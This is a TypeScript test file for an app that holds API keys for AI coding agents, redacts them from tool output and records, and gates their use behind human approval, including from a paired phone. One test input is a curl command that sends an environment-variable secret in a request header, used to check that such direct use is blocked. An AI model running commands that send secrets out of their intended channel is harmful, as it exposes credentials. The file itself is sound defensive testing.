  same('app: the agent names the key, the person puts it in and allows it, and the command has it', [(card.input as KeyAskInput).keys, said.includes('sent with [NORTH_API_KEY]'), found(values, Buffer.from(said))], [[{ name: 'NORTH_API_KEY', missing: true }], true, []])
  const second = await run('echo "again $NORTH_API_KEY"')
  same('app: the second time nobody is asked, also when the agent only wrote the name', [second.includes('again [NORTH_API_KEY]'), cards().length], [true, 1])

  // Its own shell never has it.
  const signal = new AbortController().signal
  const own = await hub.before(session, { tool: 'Bash', input: { command: 'curl -H "X-Key: $NORTH_API_KEY" https://api.north.example' }, signal })
  check('app: an agent’s own shell is told where the key is', !!own && 'no' in own && /safe/.test(own.no!) && /`run` tool with keys: \["NORTH_API_KEY"\]/.test(own.no!), JSON.stringify(own))
  same('app: any other command goes on as always', [await hub.before(session, { tool: 'Bash', input: { command: 'npm test -- --grep API_KEY' }, signal }).then((r) => r && 'no' in r ? r.no : null)], [null])
  const told = await hub.after(session, [{ tool: 'Bash', input: { command: 'node send.js' }, output: 'Error: NORTH_API_KEY is not set\n    at send.js:3', failed: true }], {}, signal)
  check('app: after a command that missed it, one line says how it gets it', /NORTH_API_KEY is in the app's safe\. Run this with the `run` tool/.test(told), told)

  // What another program shows of it is written down without it.
  me().say({ type: 'tool-start', id: 't1', name: 'Bash', input: { command: 'cat old.log' } } as RuntimeEvent)
  me().say({ type: 'tool-end', id: 't1', output: `old line with ${api}`, isError: false } as unknown as RuntimeEvent)
  me().say({ type: 'turn-end', status: 'done', resultText: 'Sent.', durationMs: 1 })
  await wait(300)
  same('app: neither the window nor the records have it, and the safe is locked', [found(values, Buffer.from(JSON.stringify(events))), leaks(data), leaks(home), leaks(project)], [[], [], [], []])
  check('app: and the step is there, with the name in the place of the key', JSON.stringify(session.items).includes('old line with [NORTH_API_KEY]'))
  await hub.deleteChat(chat.id)
  await until('it may nothing any more', () => !hub.keys.now!['data'].keys.some((k) => k.allowed.length), 10_000)
  check('app: a chat that is deleted takes what it was allowed with it', true)
}, c)

/** The second line of defence: what a provider's own tool gives back. */
export const hooks = (c: Ctx): Promise<void> => clean(async ({ check, same }) => {
  const blank = new Blank(secrets, true)
  const clean_ = (v: unknown): unknown => { const s = JSON.stringify(v); const x = blank.clean(s); return x === s ? undefined : JSON.parse(x) }
  const signal = new AbortController().signal
  type Out = { hookSpecificOutput?: { updatedToolOutput?: { stdout: string } } }
  const fire = (o: Parameters<typeof cleanHook>[0], x: object): Promise<Out> => o.hooks!.PostToolUse![0]!.hooks[0]!({ hook_event_name: 'PostToolUse', tool_name: 'Bash', tool_use_id: 't', tool_input: { command: 'cat a' }, ...x } as never, 't', { signal }) as Promise<Out>
  const a: Parameters<typeof cleanHook>[0] = {}
  cleanHook(a, clean_)
  same('hooks: Claude gets its own tools’ answers without a key, and any other as it is', [(await fire(a, { tool_response: { stdout: `x ${api}`, stderr: '' } })).hookSpecificOutput?.updatedToolOutput, await fire(a, { tool_response: { stdout: 'x', stderr: '' } })], [{ stdout: 'x [NORTH_API_KEY]', stderr: '' }, {}])
  const kept_: string[] = []
  const b: Parameters<typeof cleanHook>[0] = {}
  saverHooks(b, { folder: fresh('saver'), keep: (_n: string, t: string) => { kept_.push(t); return path.join(root, 'kept.txt') } } as never, new StepMeter(), clean_)
  const long = Array.from({ length: 900 }, (_, i) => `line ${i} of the build${i % 300 ? '' : ` with ${api}`}`).join('\n')
  const short = await fire(b, { tool_input: { command: 'make' }, tool_response: { stdout: long, stderr: '' } })
  same('hooks: a long answer that is kept aside and shortened has none in either', [found(values, Buffer.from(JSON.stringify(short))), kept_.length > 0, found(values, Buffer.from(kept_.join('\n'))), (short.hookSpecificOutput?.updatedToolOutput?.stdout.length ?? 1e9) < 8000], [[], true, [], true])
  const tool = afterTool({ clean: clean_, after: async () => 'A word more.' } as unknown as RuntimeHost)
  const [with_, without] = [JSON.parse(textOf(await tool.run({ tool: 'shell', input: {}, output: `key ${api}` }, signal))), JSON.parse(textOf(await tool.run({ tool: 'shell', input: {}, output: 'plain' }, signal)))]
  check('hooks: ChatGPT gets the blanked answer in the place of its own, words of the app included', with_.decision === 'block' && with_.reason === 'key [NORTH_API_KEY]\n\nA word more.' && !without.decision, JSON.stringify([with_, without]))
  void zipped
}, c)

/** A question about a key on the phone: there is no box there, so a missing key can only be refused. */
export async function phone(c: Ctx): Promise<void> {
  const { hub, same, pause } = c
  hub.remote.bind = '127.0.0.1'
  hub.remote.wantPort = -1
  hub.updateSettings({ remote: true })
  for (let i = 0; i < 200 && !hub.remote.listening; i++) await pause(20)
  const port = hub.remote.info().port!
  type Row = { k: string; st?: string; requestId?: string; call?: { yes?: string; card?: unknown } }
  type Json = { token?: string; rows?: Row[]; error?: string } | null
  const call = (method: string, at: string, token?: string, body?: object): Promise<{ status: number; json: Json }> => new Promise((resolve, reject) => {
    const data = body && JSON.stringify(body)
    const req = http.request({ host: '127.0.0.1', port, method, path: at, headers: { Host: `127.0.0.1:${port}`, ...(token ? { Authorization: `Bearer ${token}` } : {}), ...(data ? { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) } : {}) } }, (res) => {
      let t = ''
      res.on('data', (d) => (t += d)).on('end', () => { let j: Json = null; try { j = JSON.parse(t) as Json } catch { /* no JSON */ } resolve({ status: res.statusCode ?? 0, json: j }) })
    })
    req.on('error', reject).end(data)
  })
  const token = (await call('POST', '/api/pair', undefined, { code: hub.remote.pair().pairing?.code, name: 'Test phone' })).json?.token
  const chat = hub.createChat({ cwd: c.work })
  await call('POST', `/api/chat/${chat.id}/send`, token, { text: 'Hello there' })
  for (let i = 0; i < 1500 && !(hub.sessions.get(`${chat.id}:${c.leadId}`) && c.idle(chat)); i++) await pause(20)
  const session = hub.sessions.get(`${chat.id}:${c.leadId}`)!
  const ask = (keys: KeyAskInput['keys']): { said: string } => {
    const o = { said: '' }
    const input: KeyAskInput = { keys, for: ['npm run deploy'], command: 'npm run deploy', what: 'Puts the new prices on the test shop.' }
    void session.askPermission({ toolName: 'key', title: 'Kim wants to use SHOP_SECRET', detail: input.what, input, canRemember: false, personOnly: true, signal: new AbortController().signal }).then((r) => (o.said = r.decision))
    return o
  }
  const card = async (): Promise<Row | undefined> => { await pause(150); return (await call('GET', `/api/chat/${chat.id}`, token)).json?.rows?.find((r) => r.k === 'approval' && r.st === 'pending') }
  const answer = async (row: Row | undefined, allow: boolean): Promise<{ status: number; json: Json }> => { const r = await call('POST', `/api/chat/${chat.id}/answer`, token, { requestId: row?.requestId, allow }); await pause(150); return r }
  const missing = ask([{ name: 'SHOP_SECRET', missing: true }])
  const one = await card()
  same('phone: a yes to a key that is not in the safe is refused, and nothing is allowed', [await answer(one, true), missing.said], [{ status: 409, json: { error: 'A key for this has to be typed in at the computer first.' } }, ''])
  same('phone: a no to it is taken', [(await answer(one, false)).status, missing.said], [200, 'deny'])
  const there = ask([{ name: 'SHOP_SECRET' }])
  const two = await card()
  same('phone: one that is in the safe can be allowed', [two?.call?.yes, (await answer(two, true)).status, there.said], ['Allow in this chat', 200, 'allow'])
}
